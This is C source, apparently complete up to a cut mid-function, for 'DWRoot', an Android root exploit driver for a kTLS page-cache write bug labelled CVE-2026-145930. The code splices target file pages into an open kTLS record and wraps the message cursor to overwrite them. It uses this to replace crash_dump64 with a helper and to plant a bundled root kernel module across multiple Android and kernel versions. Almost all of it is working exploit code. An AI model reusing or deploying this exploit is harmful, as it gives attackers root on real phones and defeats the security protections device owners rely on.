// DWRoot: DirtyWrap (CVE-2026-145930) exploit driver for Android.
// Ported from DFRoot (DirtyFrag, CVE-2026-43284): the ESP/AES-CBC page-cache
// write primitive is replaced by the kTLS sk_msg cursor-wrap write.
// Everything else (libc++ hook, init trigger, dfroot.ko, bootstrap) is kept.
//
// DirtyWrap primitive (verified on OPPO PKB110, 6.6.118-android15-8):
//   1. splice target file pages into a kTLS record held open (MSG_MORE)   [slot 0]
//   2. splice 16 TCP-sourced bytes (they occupy the GCM tag's room)       [slot 1]
//   3. send() payload: sk_msg_clone() coalesces instead of adding a slot,
//      the stale cursor wraps to slot 0 -> payload lands on the file pages.
//
// Runs as shell (uid=2000) from /data/local/tmp via adb.
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <time.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#define eos(s) (s + strlen(s))

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
static char    *libcxx_ko_target;

/* Whether a libc++/libbase hook was installed. The bytes needed to undo it
 * live in the patch transaction (g_regions), so there is nothing to duplicate
 * here. */
struct PatchRestore {
    const char *lib;
    int         valid;
};

static struct PatchRestore g_libcxx_r;

/* ---- process identity guard ------------------------------------------- */

/* Kernel-side consumers of our state (the libc++ shellcode, dfroot.ko's UMH
 * chain, the netd listener) all keep init's mount namespace / default
 * fds. If this process is already chrooted or otherwise cannot see the
 * paths we are about to patch, fail before writing anything. */
static int preflight_paths(void) {
    static const char *const required[] = {
        "/system/lib64/libc++.so",
        "/apex/com.android.runtime/bin/crash_dump64",
        "/vendor/bin/insmod",
        "/proc/self/attr/exec",
    };
    for (size_t i = 0; i < sizeof(required)/sizeof(required[0]); i++) {
        if (access(required[i], F_OK) != 0) {
            printf("preflight: missing %s (%s)\n", required[i], strerror(errno));
            return -1;
        }
    }
    return 0;
}

/* ---- DirtyWrap kTLS state --------------------------------------------- */

static int g_ktls = -1;          // connected loopback TCP socket with TLS_TX
static int g_peer = -1;          // accepted peer, drained after each record
static int g_sp[2] = {-1, -1};   // socketpair sourcing the 16 filler bytes
static long g_page = 4096;       // runtime page size (sysconf, never hardcoded)

/* Record geometry (page size, chunk limit, relocation and branch checks) is
 * pure arithmetic and lives in dw_geometry.h so a host test can cover it. */
#include "dw_geometry.h"

/* The crash_dump helper is capped at 4096 bytes per request (its own buffer
 * and the argv length parse), so a bridged range can never exceed that. */
#define DW_HELPER_MAX      4096
#define DW_HELPER_TIMEOUT_MS 2000

/* TLS 1.2 AES-GCM-128 crypto_info with an all-zero key (40 bytes).
 * The key never matters - the record is corrupted on purpose. */
static const uint8_t kCryptoInfo[40] = { 0x03, 0x03, 0x33 };

static void dw_close(int *fd) {
    if (*fd >= 0) { close(*fd); *fd = -1; }
}

/* send() that never raises SIGPIPE: a reset peer must return EPIPE, not kill
 * the exploit. Kept as one helper so no call site can forget the flag. */
static ssize_t dw_send(int fd, const void *buf, size_t len, int more) {
    int flags = MSG_NOSIGNAL | (more ? MSG_MORE : 0);
    return send(fd, buf, len, flags);
}

static int g_ktls_reason;        // why the last attach failed (errno), 0 = ok

/* Turn a TCP_ULP/TLS_TX failure into the one answer that matters: is tls.ko
 * missing, did SELinux deny the setsockopt, or did the kernel accept the ULP
 * and then refuse the crypto_info (which is what a patched kTLS looks like)? */
static const char *ktls_failure_reason(int err) {
    switch (err) {
    case 0:         return "ok";
    case ENOENT:    /* no such ULP: tls module not loaded */
    case ENOPROTOOPT:
    case EOPNOTSUPP:return "tls_ulp_missing (tls.ko not loaded or not loadable)";
    case EPERM:
    case EACCES:    return "selinux_denied (setsockopt blocked)";
    case EINVAL:    return "tls_tx_rejected (ULP present, crypto_info refused)";
    case ENODEV:    return "tls_device_missing (no offload device)";
    case ENETUNREACH:
    case EHOSTUNREACH: return "loopback_down (bring lo up; the primitive needs a local TCP peer)";
    case EADDRNOTAVAIL: return "no_local_address";
    case ENOMEM:    return "out_of_memory";
    case EPROTONOSUPPORT: return "tcp_ulp_unsupported (kernel built without ULP support)";
    default:        return "unknown";
    }
}

/* Probe the primitive without writing anything: attach TLS_TX to a throwaway
 * loopback socket and report the classification. Used by "selfcheck" so a
 * missing module and a patched kernel are never reported as the same thing. */
int dw_ktls_probe(char *why, size_t why_len) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    int err = 0;
    struct sockaddr_in addr;

    if (why && why_len) why[0] = '\0';
    if (s < 0) {
        err = errno;
        goto out;
    }
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;
    if (bind(s, (struct sockaddr *)&addr, sizeof(addr)) < 0 ||
        getsockname(s, (struct sockaddr *)&addr, &(socklen_t){sizeof(addr)}) < 0 ||
        connect(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        err = errno;
        goto out;
    }
    if (setsockopt(s, SOL_TCP, TCP_ULP, "tls", 4) < 0) {
        err = errno;
        goto out;
    }
    if (setsockopt(s, SOL_TLS, TLS_TX, kCryptoInfo, sizeof(kCryptoInfo)) < 0) {
        err = errno;
        goto out;
    }
out:
    if (s >= 0) close(s);
    g_ktls_reason = err;
    if (why && why_len)
        snprintf(why, why_len, "%s (errno=%d: %s)", ktls_failure_reason(err),
                 err, err ? strerror(err) : "none");
    return err ? -1 : 0;
}

/* A fresh listener+client+accept pair. The accepted peer is kept so a record
 * can be drained from the receive side instead of the send side. */
static int ktls_open_tls(void) {
    int listener = -1, client = -1, peer = -1;
    struct sockaddr_in addr;
    socklen_t alen;

    listener = socket(AF_INET, SOCK_STREAM, 0);
    if (listener < 0) { printf("socket: %s\n", strerror(errno)); return -1; }
    {
        int one = 1;
        (void)setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    }
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;
    if (bind(listener, (struct sockaddr *)&addr, sizeof(addr)) < 0 ||
        listen(listener, 1) < 0) {
        printf("loopback bind/listen: %s\n", strerror(errno));
        goto fail;
    }
    alen = sizeof(addr);
    if (getsockname(listener, (struct sockaddr *)&addr, &alen) < 0) {
        printf("loopback getsockname: %s\n", strerror(errno));
        goto fail;
    }
    client = socket(AF_INET, SOCK_STREAM, 0);
    if (client < 0) { printf("socket: %s\n", strerror(errno)); goto fail; }
    if (connect(client, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        printf("loopback connect: %s\n", strerror(errno));
        goto fail;
    }
    peer = accept(listener, NULL, NULL);
    if (peer < 0) { printf("loopback accept: %s\n", strerror(errno)); goto fail; }
    close(listener);
    listener = -1;

    if (setsockopt(client, SOL_TCP, TCP_ULP, "tls", 4) < 0) {
        printf("setsockopt TCP_ULP tls failed (module missing / denied): %s\n",
               strerror(errno));
        goto fail;
    }
    if (setsockopt(client, SOL_TLS, TLS_TX, kCryptoInfo, sizeof(kCryptoInfo)) < 0) {
        printf("setsockopt TLS_TX: %s\n", strerror(errno));
        goto fail;
    }
    g_ktls = client;
    g_peer = peer;
    return 0;
fail:
    if (peer >= 0) close(peer);
    if (client >= 0) close(client);
    if (listener >= 0) close(listener);
    return -1;
}

static int ktls_open_filler(void) {
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_sp) < 0) {
        printf("socketpair: %s\n", strerror(errno));
        return -1;
    }
    return 0;
}

/* Rebuild the transports a failed record left dirty. A half-built TLS record
 * or leftover filler byte poisons the socket, so retrying on the same fd can
 * only fail; each side is reopened only when the attempt actually dirtied it. */
static int ktls_reset(int tls_dirty, int filler_dirty) {
    if (tls_dirty) {
        dw_close(&g_peer);
        dw_close(&g_ktls);
        if (ktls_open_tls() != 0) return -1;
    }
    if (filler_dirty) {
        dw_close(&g_sp[0]);
        dw_close(&g_sp[1]);
        if (ktls_open_filler() != 0) return -1;
    }
    return 0;
}

/* Roll over the cached skb frag. The kTLS TX scratch allocation and the
 * AF_UNIX filler splice share current->task_frag; the record only overwrites
 * the target page cache when that frag starts at compound-page offset zero.
 * SKB_FRAG_PAGE_ORDER is get_order(32768), so consuming max(page, 32768)
 * bytes through a Unix pair forces at least one fresh page. */
static int dw_frag_rollover(void) {
    enum { CHUNK = 2048, PIPES = 8 };
    const size_t minimum = 32768;
    size_t target = (size_t)g_page > minimum ? (size_t)g_page : minimum;
    int pair[2] = {-1, -1};
    int pipes[PIPES][2];
    size_t i, pipe_index = 0;
    unsigned char chunk[CHUNK];

    for (i = 0; i < PIPES; i++) { pipes[i][0] = -1; pipes[i][1] = -1; }
    memset(chunk, 0, sizeof(chunk));

    if (socketpair(AF_UNIX, SOCK_STREAM, 0, pair) < 0) {
        printf("frag rollover: socketpair: %s\n", strerror(errno));
        return -1;
    }
    for (i = 0; i < PIPES; i++) {
        if (pipe(pipes[i]) < 0) {
            printf("frag rollover: pipe: %s\n", strerror(errno));
            goto fail;
        }
    }
    while (target > 0) {
        size_t n = target < CHUNK ? target : CHUNK;
        if (dw_send(pair[1], chunk, n, 0) != (ssize_t)n) {
            printf("frag rollover: send: %s\n", strerror(errno));
            goto fail;
        }
        if (splice(pair[0], NULL, pipes[pipe_index][1], NULL, n, 0) != (ssize_t)n) {
            printf("frag rollover: splice: %s\n", strerror(errno));
            goto fail;
        }
        target -= n;
        pipe_index = (pipe_index + 1) % PIPES;
    }
    for (i = 0; i < PIPES; i++) { close(pipes[i][1]); close(pipes[i][0]); }
    close(pair[1]); close(pair[0]);
    return 0;
fail:
    for (i = 0; i < PIPES; i++) {
        if (pipes[i][1] >= 0) close(pipes[i][1]);
        if (pipes[i][0] >= 0) close(pipes[i][0]);
    }
    close(pair[1]); close(pair[0]);
    return -1;
}

static int ktls_setup(void) {
    long page = sysconf(_SC_PAGESIZE);
    if (page <= 0 || (page & (page - 1)) != 0) {
        printf("unsupported page size %ld\n", page);
        return -1;
    }
    g_page = page;
    if (ktls_open_tls() != 0) return -1;
    if (ktls_open_filler() != 0) return -1;
    return 0;
}

/* ---- crash_dump64 bridge (for vendor_file targets shell cannot read) --- */

/* vfork + exec crash_dump64 (patched to splicehelper), with the write end
 * dup2'd onto the fd the helper writes to. bind mount from the bootstrap
 * stage is not required: only the page cache content matters.
 * Returns the wait status, or -1 on a fork failure. */
static int spawn_crash_dump(off_t offset, int len, int write_fd, const char *mode)
{
    char offstr[24], lenstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    snprintf(lenstr, sizeof(lenstr), "%d", len);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) { printf("vfork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        /* read mode writes to fd 0 (OUT_FD), splice mode to fd 1 (PIPE_FD) */
        if (dup2(write_fd, mode ? 0 : 1) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, mode, lenstr, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, "", lenstr, NULL);
        _exit(1);
    }
    return pid;
}

/* Reap the helper with a deadline: a helper stuck on a dead file or a
 * saturated pipe must not hang the whole exploit. Returns the wait status,
 * or -1 when it had to be killed. */
static int wait_helper(int pid, int timeout_ms)
{
    struct timespec start, now;
    int status = 0;

    if (pid < 0) return -1;
    clock_gettime(CLOCK_MONOTONIC, &start);
    for (;;) {
        pid_t r = TEMP_FAILURE_RETRY(waitpid(pid, &status, WNOHANG));
        if (r == pid) return status;
        if (r < 0) return -1;
        clock_gettime(CLOCK_MONOTONIC, &now);
        long elapsed = (now.tv_sec - start.tv_sec) * 1000L +
                       (now.tv_nsec - start.tv_nsec) / 1000000L;
        if (elapsed >= timeout_ms) {
            kill(pid, SIGKILL);
            (void)TEMP_FAILURE_RETRY(waitpid(pid, &status, 0));
            printf("crash_dump helper timed out after %d ms\n", timeout_ms);
            return -1;
        }
        usleep(1000);
    }
}

/* Read len bytes from vendor file at offset via the crash_dump bridge. */
static int read_vendor_content(off_t offset, uint8_t *buf, int len) {
    int rdpipe[2];
    int n = 0;
    int status = -1;

    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }
    {
        /* splicehelper's ABI is argv = {self, offset, path, mode, len}: mode
         * "r" reads the file into fd 0, mode "" splices file pages into fd 1.
         * This driver and p7a/dirtywrap/src/splicehelper.c must stay in step;
         * the LSPrivilege helper blob has a different order and is not
         * interchangeable. */
        int pid = spawn_crash_dump(offset, len, rdpipe[1], "r");
        close(rdpipe[1]);
        status = wait_helper(pid, DW_HELPER_TIMEOUT_MS);
    }
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0) {
        while (n < len) {
            ssize_t r = read(rdpipe[0], buf + n, (size_t)(len - n));
            if (r < 0) {
                if (errno == EINTR) continue;
                break;
            }
            if (r == 0) break;
            n += (int)r;
        }
    }
    close(rdpipe[0]);
    if (n != len) {
        if (status >= 0 && WIFEXITED(status)) {
            static const char *const meanings[] = {
                "success",
                "open failed or read returned fewer bytes than requested",
                "write to pipe returned fewer bytes than requested",
                "OUT_FD is not a pipe (fd sanitized by SELinux transition?)",
            };
            int ec = WEXITSTATUS(status);
            printf("read_vendor at 0x%lx got %d/%d bytes: exit %d (%s)\n",
                   (long)offset, n, len, ec,
                   ec < 4 ? meanings[ec] : "unknown");
        } else if (status >= 0 && WIFSIGNALED(status)) {
            printf("read_vendor at 0x%lx got %d/%d bytes: signal %d\n",
                   (long)offset, n, len, WTERMSIG(status));
        } else {
            printf("read_vendor at 0x%lx got %d/%d bytes (helper failed/timed out)\n",
                   (long)offset, n, len);
        }
        return -1;
    }
    return 0;
}

/* Stage len bytes of file pages into pipe_write through the crash_dump
 * bridge. */
static int splice_vendor_pages(off_t offset, int len, int pipe_write) {
    int pid = spawn_crash_dump(offset, len, pipe_write, NULL);
    int status = wait_helper(pid, DW_HELPER_TIMEOUT_MS);
    if (status < 0 || !WIFEXITED(status) || WEXITSTATUS(status) != 0) {
        printf("splice helper failed status=0x%x\n", status);
        return -1;
    }
    return 0;
}

/* ---- patch transaction -------------------------------------------------- */

struct DwRegion;
static int dw_region_register(const char *path, size_t off, size_t len,
                              int use_helper);
static int dw_region_patch(int id, const char *payload);
/* Only write this region back once `marker` exists. */
static void dw_region_gate_restore(int id, const char *marker);

/* ---- DirtyWrap write --------------------------------------------------- */


/* One record attempt. Returns 1 = completed, 0 = clean failure (nothing was
 * written, transports may be dirty), -1 = indeterminate (a payload was sent,
 * so the page may or may not hold it and no retry is safe). */
static int dw_attempt(int file_fd, int use_helper, size_t off,
                      const char *payload, size_t n,
                      int *tls_dirty, int *filler_dirty) {
    int pfd[2] = {-1, -1};
    int ok = 0;

    *tls_dirty = 0;
    *filler_dirty = 0;

    if (pipe(pfd) < 0) { printf("pipe: %s\n", strerror(errno)); return 0; }

    /* 1. get target file pages into the pipe */
    if (use_helper) {
        if (splice_vendor_pages((off_t)off, (int)n, pfd[1]) != 0) goto done;
    } else {
        off_t foff = (off_t)off;
        if (splice(file_fd, &foff, pfd[1], NULL, n, SPLICE_F_MOVE) != (ssize_t)n) {
            printf("splice file: %s\n", strerror(errno));
            goto done;
        }
    }

    /* The kTLS scratch and the filler splice share current->task_frag, and the
     * record only overwrites the page cache when that frag starts at offset 0
     * of a fresh compound page. */ 
    if (dw_frag_rollover() != 0) goto done;

    /* 2. move file pages into the kTLS record (slot 0), keep the record open */
    if (splice(pfd[0], NULL, g_ktls, NULL, n, SPLICE_F_MORE) != (ssize_t)n) {
        printf("stage ktls-splice-file n=%zu errno=%s\n", n, strerror(errno));
        goto dirty_tls;
    }
    /* 3. 16 TCP-sourced bytes take the tag's room (slot 1) */
    if (dw_send(g_sp[0], "CCCCCCCCCCCCCCCC", DW_FILLER_LEN, 0) != DW_FILLER_LEN) {
        printf("stage filler-send errno=%s\n", strerror(errno));
        *filler_dirty = 1;
        goto dirty_tls;
    }
    if (splice(g_sp[1], NULL, pfd[1], NULL, DW_FILLER_LEN, 0) != DW_FILLER_LEN) {
        printf("stage filler-splice errno=%s\n", strerror(errno));
        *filler_dirty = 1;
        goto dirty_tls;
    }
    if (splice(pfd[0], NULL, g_ktls, NULL, DW_FILLER_LEN, SPLICE_F_MORE) !=
        (ssize_t)DW_FILLER_LEN) {
        printf("stage ktls-splice-filler errno=%s\n", strerror(errno));
        goto dirty_tls;
    }

    /* 4. the wrap: payload lands on slot 0 = file pages */
    if (dw_send(g_ktls, payload, n, 1) != (ssize_t)n) {
        printf("stage payload-send errno=%s\n", strerror(errno));
        goto indeterminate;
    }
    /* flush the record and drain from the receive side */
    if (dw_send(g_ktls, "Z", 1, 0) != 1) {
        printf("stage flush errno=%s\n", strerror(errno));
        goto indeterminate;
    }
    {
        uint8_t drain[4096];
        for (;;) {
            ssize_t r = recv(g_peer, drain, sizeof(drain), MSG_DONTWAIT);
            if (r > 0) continue;
            if (r == 0) break;
            if (errno == EINTR) continue;
            if (errno == EAGAIN || errno == EWOULDBLOCK) break;
            printf("stage drain errno=%s\n", strerror(errno));
            goto indeterminate;
        }
    }
    /* verify before claiming success */
    {
        uint8_t check[4096];
        int vr;
        if (use_helper)
            vr = read_vendor_content((off_t)off, check, (int)n);
        else {
            ssize_t r = pread(file_fd, check, n, (off_t)off);
            vr = (r == (ssize_t)n) ? 0 : -1;
        }
        if (vr != 0 || memcmp(check, payload, n) != 0) goto indeterminate;
    }
    ok = 1;
    goto done;

dirty_tls:
    *tls_dirty = 1;
    goto done;
indeterminate:
    *tls_dirty = 1;
    ok = -1;
done:
    if (pfd[0] >= 0) close(pfd[0]);
    if (pfd[1] >= 0) close(pfd[1]);
    return ok;
}

/* Write len payload bytes into path's page cache starting at foff.
 * use_helper=0: splice file pages directly (file readable by shell).
 * use_helper=1: splice via crash_dump64 bridge (vendor_file).
 *
 * Every chunk is one TLS record and each record is retried only while nothing
 * has been written; once a payload has gone out the chunk is reported instead
 * of retried, because a second write would race the first. Returns 0 only
 * when every chunk read back as the payload. */
static int patch_file_dw(const char *path, const char *payload, size_t len,
                         size_t foff, int use_helper) {
    enum { RETRIES_PER_CHUNK = 8 };
    int file_fd = -1;
    size_t pos = 0;
    int last_errno = 0;

    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s: %s\n", path, strerror(errno));
            return -1;
        }
    }
    while (pos < len) {
        size_t n = len - pos;
        size_t limit = dw_chunk_limit((size_t)g_page, foff + pos);
        int retry;

        if (n > limit) n = limit;
        /* The crash_dump helper takes a 4096-byte cap and a single read(). */
        if (use_helper && n > DW_HELPER_MAX) n = DW_HELPER_MAX;

        for (retry = 0; ; retry++) {
            int tls_dirty = 0, filler_dirty = 0;
            int rc;

            if (retry >= RETRIES_PER_CHUNK) {
                printf("patch_file_dw: giving up at 0x%zx after %d attempts "
                       "(last errno=%d: %s)\n", foff + pos, retry, last_errno,
                       strerror(last_errno));
                goto fail;
            }
            errno = 0;
            rc = dw_attempt(file_fd, use_helper, foff + pos, payload + pos, n,
                            &tls_dirty, &filler_dirty);
            if (rc > 0) break;
            last_errno = errno;
            if (rc < 0) {
                /* A payload went out: the page may hold it or not, and a
                 * second write would race the first. Report, never retry. */
                printf("patch_file_dw: indeterminate write at 0x%zx\n", foff + pos);
                goto fail;
            }
            if (tls_dirty || filler_dirty) {
                if (ktls_reset(tls_dirty, filler_dirty) != 0) {
                    printf("patch_file_dw: transport reset failed\n");
                    goto fail;
                }
            }
            printf("patch_file_dw: retry at 0x%zx (attempt %d)\n", foff + pos,
                   retry + 1);
        }
        pos += n;
    }

    if (!use_helper) close(file_fd);
    printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return 0;
fail:
    if (!use_helper) close(file_fd);
    return -1;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;
extern uint32_t libcxx_mutex_off;

static char g_run_tag[24];   /* unique per-run marker suffix, e.g. "31415" */
static const char *g_stage = "/data/local/tmp/dwroot";  /* overridable via argv[1] */

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char dfroot_ko_12_5_10_start[], dfroot_ko_12_5_10_end[];
extern char dfroot_ko_13_5_10_start[], dfroot_ko_13_5_10_end[];
extern char dfroot_ko_13_5_15_start[], dfroot_ko_13_5_15_end[];
extern char dfroot_ko_14_5_15_start[], dfroot_ko_14_5_15_end[];
extern char dfroot_ko_14_6_1_start[],  dfroot_ko_14_6_1_end[];
extern char dfroot_ko_15_6_6_start[],  dfroot_ko_15_6_6_end[];
extern char dfroot_ko_16_6_12_start[], dfroot_ko_16_6_12_end[];
extern char dfroot_ko_17_6_18_start[], dfroot_ko_17_6_18_end[];
extern char splice_helper_start[], splice_helper_end[];

struct KoImage { int android_release, kver_major, kver_minor; const char *start, *end; };

static const struct KoImage *select_ko_image(int andr, int major, int minor) {
    static const struct KoImage imgs[] = {
        {12, 5, 10, dfroot_ko_12_5_10_start, dfroot_ko_12_5_10_end},
        {13, 5, 10, dfroot_ko_13_5_10_start, dfroot_ko_13_5_10_end},
        {13, 5, 15, dfroot_ko_13_5_15_start, dfroot_ko_13_5_15_end},
        {14, 5, 15, dfroot_ko_14_5_15_start, dfroot_ko_14_5_15_end},
        {14, 6,  1, dfroot_ko_14_6_1_start,  dfroot_ko_14_6_1_end},
        {15, 6,  6, dfroot_ko_15_6_6_start,  dfroot_ko_15_6_6_end},
        {16, 6, 12, dfroot_ko_16_6_12_start, dfroot_ko_16_6_12_end},
        {17, 6, 18, dfroot_ko_17_6_18_start, dfroot_ko_17_6_18_end},
    };
    for (size_t i = 0; i < sizeof(imgs)/sizeof(imgs[0]); i++) {
        if (imgs[i].kver_major == major && imgs[i].kver_minor == minor &&
            imgs[i].android_release == andr)
            return &imgs[i];
    }
    return NULL;
}

static int read_device_versions(int *andr, int *major, int *minor) {
    struct utsname u;
    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;
    const char *m = strstr(u.release, "android");
    if (!m) {
        printf("uname -r is missing Android version, trying getprop\n");
        char vendor_ver[5] = {0};
        char release[15];
        FILE *f = popen("getprop ro.vendor.build.version.release", "r");
        if (!f) return -1;
        if (!fgets(vendor_ver, sizeof(vendor_ver), f)) { pclose(f); return -1; }
        pclose(f);
        if (!vendor_ver[0]) return -1;
        sprintf(release, "android");
        sprintf(eos(release), "%s", vendor_ver);
        m = release;
    }
    *andr = atoi(m + 7);
    return (*andr > 0) ? 0 : -1;
}

/* Write splicehelper into crash_dump64 page cache. Doubles as the
 * vulnerability check: if verification fails the device is not vulnerable. */
static int patch_helper(void) {
    size_t len = (size_t)(splice_helper_end - splice_helper_start);
    int id;

    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", len);
    id = dw_region_register(kCrashDump, 0, len, 0);
    if (id < 0) { printf("patch: cannot snapshot crash_dump64\n"); return -1; }
    if (dw_region_patch(id, splice_helper_start) != 0) {
        printf("patch: crash_dump64 patch failed\n");
        return -1;
    }
    return 0;
}

static int patch_ko(void) {
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(andr, major, minor);
    if (!ko || ko->start == ko->end) {
        printf("Unsupported kernel %d.%d android %d\n", major, minor, andr); return 1;
    }
    printf("Using KMI: android%d-%d.%d\n",
             ko->android_release, ko->kver_major, ko->kver_minor);

    size_t len = (size_t)(ko->end - ko->start);
    printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
    {
        int id = dw_region_register(libcxx_ko_target, 0, len, 1);
        if (id < 0) {
            printf("patch: cannot snapshot %s\n", libcxx_ko_target);
            return -1;
        }
        /* The kernel maps this image while init_module runs; the marker the
         * module's own code writes is the only proof that read is over. */
        dw_region_gate_restore(id, "/dev/dfm0");
        if (dw_region_patch(id, ko->start) != 0) {
            printf("patch: %s patch failed\n", libcxx_ko_target);
            return -1;
        }
    }
    return 0;
}

/* ---- patch transaction -------------------------------------------------- */

/* Every page-cache region this run overwrites, with the bytes it held before
 * the write. Restoring is a real byte-level undo: fadvise drops clean pages
 * and flushes dirty ones, which is not the same thing. */
struct DwRegion {
    const char *path;
    size_t      off;
    size_t      len;
    int         use_helper;
    int         patched;
    /* Marker that must exist before this region may be written back. The
     * module image is the only region the kernel itself reads: restoring it
     * while init_module is still pulling bytes out of the page cache would
     * hand the kernel a half-old, half-new module. /dev/dfm0 is touched by the
     * module's own code, so its presence proves the load finished. NULL means
     * "restore anytime". */
    const char *restore_gate;
    unsigned char *orig;
};

static struct DwRegion g_regions[4];
static int g_region_count;

/* Snapshot `len` bytes at `off` before patching. Returns the region index, or
 * -1 when the read fails (then nothing at that site may be written). */
static int dw_region_register(const char *path, size_t off, size_t len,
                              int use_helper) {
    unsigned char *orig;
    int fd;

    if (g_region_count >= (int)(sizeof(g_regions)/sizeof(g_regions[0]))) {
        printf("region table full (%d)\n", g_region_count);
        return -1;
    }
    orig = malloc(len ? len : 1);
    if (!orig) return -1;

    if (use_helper) {
        if (read_vendor_content((off_t)off, orig, (int)len) != 0) {
            free(orig);
            return -1;
        }
    } else {
        fd = open(path, O_RDONLY);
        if (fd < 0) {
            printf("open %s for snapshot: %s\n", path, strerror(errno));
            free(orig);
            return -1;
        }
        if (pread(fd, orig, len, (off_t)off) != (ssize_t)len) {
            printf("snapshot of %s+0x%zx failed\n", path, off);
            close(fd);
            free(orig);
            return -1;
        }
        close(fd);
    }

    g_regions[g_region_count].path = path;
    g_regions[g_region_count].off = off;
    g_regions[g_region_count].len = len;
    g_regions[g_region_count].use_helper = use_helper;
    g_regions[g_region_count].patched = 0;
    g_regions[g_region_count].restore_gate = NULL;
    g_regions[g_region_count].orig = orig;
    return g_region_count++;
}

static void dw_region_gate_restore(int id, const char *marker) {
    if (id >= 0 && id < g_region_count)
        g_regions[id].restore_gate = marker;
}

/* Patch a registered region, but only if it still holds what we snapshotted.
 * A mismatch means a previous run (or another process) already changed the
 * page, so writing would make the restore ambiguous: refuse instead. */
static int dw_region_patch(int id, const char *payload) {
    struct DwRegion *r;
    unsigned char *cur;
    int rc;

    if (id < 0 || id >= g_region_count) return -1;
    r = &g_regions[id];

    cur = malloc(r->len ? r->len : 1);
    if (!cur) return -1;
    if (r->use_helper) {
        rc = read_vendor_content((off_t)r->off, cur, (int)r->len);
    } else {
        int fd = open(r->path, O_RDONLY);
        rc = -1;
        if (fd >= 0) {
            rc = pread(fd, cur, r->len, (off_t)r->off) == (ssize_t)r->len ? 0 : -1;
            close(fd);
        }
    }
    if (rc == 0 && memcmp(cur, r->orig, r->len) != 0) {
        printf("%s+0x%zx changed since the snapshot; refusing to patch\n",
               r->path, r->off);
        rc = -1;
    }
    free(cur);
    if (rc != 0) return -1;

    rc = patch_file_dw(r->path, payload, r->len, r->off, r->use_helper);
    if (rc == 0) r->patched = 1;
    return rc;
}

/* Put every patched region back, newest first, verifying each one. Returns 0
 * only when all of them read back as the original bytes. */
static int dw_regions_restore(void) {
    int clean = 1;
    int i;

    for (i = g_region_count - 1; i >= 0; i--) {
